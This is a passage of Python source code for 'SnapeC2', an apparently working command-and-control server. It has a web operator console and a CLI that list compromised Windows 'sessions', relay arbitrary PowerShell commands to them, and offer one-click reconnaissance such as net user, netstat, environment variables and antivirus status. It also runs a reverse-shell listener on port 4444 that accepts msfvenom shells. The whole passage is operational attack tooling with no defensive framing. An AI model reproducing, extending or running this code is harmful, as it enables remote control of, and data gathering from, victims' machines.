      <button class="qb" onclick="quickCmd('net user')">net user</button>
      <button class="qb" onclick="quickCmd('Get-Process | Select-Object Name,Id | Format-Table -AutoSize')">processes</button>
      <button class="qb" onclick="quickCmd('dir C:\\\\Users')">dir users</button>
      <button class="qb" onclick="quickCmd('Get-ChildItem Env:')">env vars</button>
      <button class="qb" onclick="quickCmd('netstat -ano')">netstat</button>
      <button class="qb" onclick="quickCmd('Get-MpComputerStatus | Select-Object RealTimeProtectionEnabled,AntivirusEnabled')">av status</button>
      <button class="qb" onclick="quickCmd('Get-LocalUser')">local users</button>
      <button class="qb" onclick="quickCmd('(Get-WmiObject Win32_ComputerSystem).TotalPhysicalMemory/1GB')">memory</button>
    </div>
    <div class="output" id="output">
      <span class="sys">// Connected to session #${sid} — ${sess.username}@${sess.hostname} — ${sess.connected}</span>\n<span class="sys">// ${alive ? 'Session is active. Type a command below.' : 'Session is dead. No commands can be sent.'}</span>\n\n</div>
    <div class="inp-row">
      <div class="inp-prompt">PS #${sid} ❯</div>
      <input type="text" class="cmd-in" id="cmd-in"
             placeholder="${alive ? 'Enter PowerShell command...' : 'session dead'}"
             ${!alive ? 'disabled' : ''}
             onkeydown="handleKey(event)" autocomplete="off" spellcheck="false" />
      <button class="exec-btn" onclick="sendCmd()" ${!alive ? 'disabled' : ''}>EXEC ▶</button>
    </div>
  `;
  document.getElementById('cmd-in')?.focus();
}

function handleKey(e) {
  if (e.key === 'Enter') {
    sendCmd();
  } else if (e.key === 'ArrowUp') {
    e.preventDefault();
    if (histIdx < cmdHistory.length - 1) {
      histIdx++;
      document.getElementById('cmd-in').value = cmdHistory[cmdHistory.length - 1 - histIdx];
    }
  } else if (e.key === 'ArrowDown') {
    e.preventDefault();
    if (histIdx > 0) {
      histIdx--;
      document.getElementById('cmd-in').value = cmdHistory[cmdHistory.length - 1 - histIdx];
    } else {
      histIdx = -1;
      document.getElementById('cmd-in').value = '';
    }
  }
}

function quickCmd(cmd) {
  const inp = document.getElementById('cmd-in');
  if (inp) { inp.value = cmd; sendCmd(); }
}

async function sendCmd() {
  const input = document.getElementById('cmd-in');
  if (!input || !activeSid) return;
  const cmd = input.value.trim();
  if (!cmd) return;

  cmdHistory.push(cmd);
  histIdx = -1;
  input.value = '';
  cmdCount++;
  document.getElementById('s-cmds').textContent = cmdCount;

  const out = document.getElementById('output');
  const now = new Date().toTimeString().slice(0,8);
  out.innerHTML += `<span class="ts">[${now}]</span> <span class="cmd-echo">PS #${activeSid} ❯ ${escHtml(cmd)}</span>\n`;
  out.innerHTML += `<span class="sys">         ⟳ executing...</span>\n`;
  out.scrollTop = out.scrollHeight;

  const data = await api('/api/exec', 'POST', {session_id: activeSid, command: cmd});

  out.innerHTML = out.innerHTML.replace('<span class="sys">         ⟳ executing...</span>\n', '');

  if (data && data.output !== undefined) {
    const isErr = /error|exception|denied|failed/i.test(data.output);
    const cls   = isErr ? 'err-out' : 'out';
    out.innerHTML += `<span class="${cls}">${escHtml(data.output)}</span>\n\n`;
  } else {
    out.innerHTML += `<span class="err-out">         ✗ no response — session may be dead</span>\n\n`;
  }
  out.scrollTop = out.scrollHeight;
}

function escHtml(s) {
  return String(s).replace(/&/g,'&amp;').replace(/</g,'&lt;').replace(/>/g,'&gt;');
}
</script>
</body>
</html>"""


class C2Handler(BaseHTTPRequestHandler):
    def log_message(self, *_): pass

    def send_json(self, data, code=200):
        body = json.dumps(data).encode()
        self.send_response(code)
        self.send_header("Content-Type", "application/json")
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()
        self.wfile.write(body)

    def send_html(self, html: str):
        body = html.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_OPTIONS(self):
        self.send_response(200)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.send_header("Access-Control-Allow-Methods", "GET,POST,OPTIONS")
        self.send_header("Access-Control-Allow-Headers", "Authorization,Content-Type")
        self.end_headers()

    def do_GET(self):
        path = urlparse(self.path).path

        if path == "/" or path == "/index.html":
            self.send_html(HTML_PAGE)
            return

        if path == "/api/sessions":
            if not check_auth(self):
                self.send_json({"error": "unauthorized"}, 401); return
            SM.prune()
            self.send_json({"sessions": [s.info_dict() for s in SM.all()]})
            return

        if path == "/api/logs":
            if not check_auth(self):
                self.send_json({"error": "unauthorized"}, 401); return
            self.send_json({"logs": LOG[-100:]})
            return

        self.send_json({"error": "not found"}, 404)

    def do_POST(self):
        path    = urlparse(self.path).path
        length  = int(self.headers.get("Content-Length", 0))
        body    = json.loads(self.rfile.read(length) or b"{}") if length else {}

        if path == "/api/login":
            pw = body.get("password", "")
            if pw == WEB_PASSWORD:
                t = make_token(pw + str(time.time()))
                TOKENS.add(t)
                self.send_json({"ok": True, "token": t})
            else:
                log(f"Failed login from {self.client_address[0]}", "err")
                self.send_json({"ok": False})
            return

        if not check_auth(self):
            self.send_json({"error": "unauthorized"}, 401); return

        if path == "/api/exec":
            sid  = body.get("session_id")
            cmd  = body.get("command", "")
            sess = SM.get(sid)
            if not sess:
                self.send_json({"error": "session not found"}); return
            if not sess.alive:
                self.send_json({"output": "[session is dead]"}); return
            log(f"#{sid} CMD: {cmd}", "star")
            output = sess.send(cmd)
            sess.last_seen = datetime.datetime.now()
            self.send_json({"output": output})
            return

        self.send_json({"error": "not found"}, 404)


def web_server(host: str, port: int):
    srv = HTTPServer((host, port), C2Handler)
    log(f"Web UI on http://{host}:{port}", "ok")
    srv.serve_forever()

def _cli_help():
    w = 60
    print(f"\n  {C['d']}╔{'═'*w}╗{C['R']}")
    print(f"  {C['d']}║{C['R']}  {C['y']}SnapeC2 — COMMAND REFERENCE{C['R']}{' '*(w-33)}{C['d']}║{C['R']}")
    print(f"  {C['d']}╠{'═'*w}╣{C['R']}")
    cmds = [
        ("sessions",          "list all active/dead sessions"),
        ("interact <id>",     "drop into interactive shell with session"),
        ("exec <id> <cmd>",   "execute single command on session"),
        ("kill <id>",         "terminate a session"),
        ("prune",             "remove all dead sessions from list"),
        ("clear",             "clear the terminal screen"),
        ("exit / quit",       "shutdown the C2 server"),
    ]
    for name, desc in cmds:
        pad = w - len(name) - len(desc) - 6
        print(f"  {C['d']}║{C['R']}  {C['c']}{name:<22}{C['R']}  {C['d']}{desc}{C['R']}{' '*max(pad,0)}{C['d']}║{C['R']}")
    print(f"  {C['d']}╚{'═'*w}╝{C['R']}\n")


def cli_loop():
    time.sleep(1)
    print(f"\n{INFO} Type {C['c']}help{C['R']} for commands  |  Web UI is the primary interface\n")

    while True:
        try:
            alive_count = len(SM.alive())
            sess_indicator = f"{C['g']}({alive_count}){C['R']} " if alive_count else ""
            line = input(f"  {C['d']}[{C['R']}{C['r']}SNAPE{C['R']}{C['d']}]{C['R']} {sess_indicator}{C['y']}▶{C['R']} ").strip()
        except (EOFError, KeyboardInterrupt):
            break

        if not line:
            continue

        parts = line.split(None, 2)
        cmd   = parts[0].lower()

        if cmd in ("help", "?"):
            _cli_help()

        elif cmd == "sessions":
            SM.prune()
            sessions = SM.all()
            if not sessions:
                print(f"\n  {C['d']}╌╌ no sessions yet — waiting for targets ╌╌{C['R']}\n")
                continue
            w = 76
            print(f"\n  {C['d']}┌{'─'*3}┬{'─'*17}┬{'─'*30}┬{'─'*9}┬{'─'*12}┐{C['R']}")
            print(f"  {C['d']}│{C['R']} {C['y']}{'ID':<2}{C['R']} {C['d']}│{C['R']} {C['y']}{'IP':<15}{C['R']} {C['d']}│{C['R']} {C['y']}{'USER@HOST':<28}{C['R']} {C['d']}│{C['R']} {C['y']}{'STATUS':<7}{C['R']} {C['d']}│{C['R']} {C['y']}{'CONNECTED':<10}{C['R']} {C['d']}│{C['R']}")
            print(f"  {C['d']}├{'─'*3}┼{'─'*17}┼{'─'*30}┼{'─'*9}┼{'─'*12}┤{C['R']}")
            for s in sessions:
                stat_str  = f"{C['g']}● ALIVE{C['R']}" if s.alive else f"{C['r']}○ DEAD {C['R']}"
                uh = (s.username + "@" + s.hostname)[:28]
                ts = s.connected.strftime("%H:%M:%S")
                print(f"  {C['d']}│{C['R']} {C['c']}{s.id:<2}{C['R']} {C['d']}│{C['R']} {s.addr:<15} {C['d']}│{C['R']} {uh:<28} {C['d']}│{C['R']} {stat_str}  {C['d']}│{C['R']} {C['d']}{ts:<10}{C['R']} {C['d']}│{C['R']}")
            print(f"  {C['d']}└{'─'*3}┴{'─'*17}┴{'─'*30}┴{'─'*9}┴{'─'*12}┘{C['R']}\n")

        elif cmd == "interact" and len(parts) >= 2:
            try:
                sid  = int(parts[1])
                sess = SM.get(sid)
                if not sess:
                    print(f"\n  {ERR} session {C['y']}#{sid}{C['R']} not found\n"); continue
                if not sess.alive:
                    print(f"\n  {ERR} session {C['y']}#{sid}{C['R']} is dead\n"); continue
                print(f"\n  {OK} Entering session {C['c']}#{sid}{C['R']} — {C['y']}{sess.username}@{sess.hostname}{C['R']}  ({sess.addr})")
                print(f"  {C['d']}Type {C['R']}{C['r']}back{C['R']}{C['d']} to return to C2 prompt{C['R']}\n")
                while sess.alive:
                    try:
                        icmd = input(f"  {C['r']}PS{C['R']} {C['c']}#{sid}{C['R']}{C['d']}❯{C['R']} ").strip()
                    except (EOFError, KeyboardInterrupt):
                        break
                    if icmd.lower() == "back":
                        print(f"\n  {INFO} Returned to C2\n"); break
                    if icmd:
                        print(f"  {C['d']}executing...{C['R']}")
                        out = sess.send(icmd)
                        print(f"\n{C['g']}{out}{C['R']}\n")
                if not sess.alive:
                    print(f"\n  {ERR} Session {C['y']}#{sid}{C['R']} died\n")
            except ValueError:
                print(f"\n  {ERR} invalid session id\n")

        elif cmd == "exec" and len(parts) >= 3:
            try:
                sid  = int(parts[1])
                icmd = parts[2]
                sess = SM.get(sid)
                if not sess:
                    print(f"\n  {ERR} session not found\n"); continue
                print(f"  {C['d']}[#{sid}] {C['R']}{C['c']}{icmd}{C['R']}")
                out = sess.send(icmd)
                print(f"\n{C['g']}{out}{C['R']}\n")
            except ValueError:
                print(f"\n  {ERR} invalid session id\n")

        elif cmd == "kill" and len(parts) >= 2:
            try:
                sid  = int(parts[1])
                sess = SM.get(sid)
                if sess:
                    sess.alive = False
                    print(f"\n  {OK} session {C['y']}#{sid}{C['R']} terminated\n")
                else:
                    print(f"\n  {ERR} session not found\n")
            except ValueError:
                pass

        elif cmd == "prune":
            before = len(SM.all())
            SM.prune()
            after  = len(SM.all())
            print(f"\n  {OK} pruned {C['y']}{before - after}{C['R']} dead session(s)  {C['d']}({after} remaining){C['R']}\n")

        elif cmd == "clear":
            os.system("cls" if os.name == "nt" else "clear")

        elif cmd in ("exit", "quit"):
            print(f"\n  {ERR} {C['r']}Shutting down SnapeC2...{C['R']}\n")
            os._exit(0)

        else:
            print(f"  {C['d']}unknown command — type {C['R']}{C['c']}help{C['R']}{C['d']} for a list{C['R']}")


# ══════════════════════════════════════════════════════════════
# MAIN
# ══════════════════════════════════════════════════════════════

def get_args():
    p = argparse.ArgumentParser(
        prog=f"python3 {sys.argv[0]}",
        description="SnapeC2 Server",
        formatter_class=argparse.RawTextHelpFormatter
    )
    p.add_argument("--host",      default="0.0.0.0",       help="Bind address (default: 0.0.0.0)")
    p.add_argument("--port",      type=int, default=4444,  help="Shell listener port (default: 4444)")
    p.add_argument("--web-port",  type=int, default=8080,  help="Web UI port (default: 8080)")
    p.add_argument("--password",  default="snapec2",       help="Web UI password (default: snapec2)")
    p.add_argument("--key",       default="snapec2_secret", help="Shared HMAC key for implant auth")
    p.add_argument("--no-auth",   action="store_true",      help="Disable challenge-response (for msfvenom/legacy shells)")
    p.add_argument("--no-cli",    action="store_true",     help="Disable interactive CLI")
    p.add_argument("--no-banner", action="store_true")
    return p.parse_args()


def main():
    args = get_args()

    global WEB_PASSWORD, SHARED_KEY, NO_AUTH
    WEB_PASSWORD = args.password
    SHARED_KEY   = args.key.encode()
    NO_AUTH      = args.no_auth

    signal.signal(signal.SIGINT, lambda s, f: (print(f"\n{ERR} Shutting down..."), os._exit(0)))

    if not args.no_banner:
        banner()

    log(f"SnapeC2 v{VERSION} starting...", "star")
    log(f"Shell listener : {args.host}:{args.port}", "info")
    log(f"Web UI         : http://{args.host}:{args.web_port}", "info")
    log(f"Password       : {args.password}", "info")
    log(f"Auth           : {'DISABLED (--no-auth)' if NO_AUTH else f'HMAC-SHA256 key={args.key}'}", "info")
    print()

    # Start shell listener thread
    t1 = threading.Thread(target=shell_listener, args=(args.host, args.port), daemon=True)
    t1.start()

    # Start web server thread
    t2 = threading.Thread(target=web_server, args=(args.host, args.web_port), daemon=True)
    t2.start()

    # CLI runs in main thread (or skip with --no-cli)
    if not args.no_cli:
        cli_loop()
    else:
        t1.join()


if __name__ == "__main__":
    main()
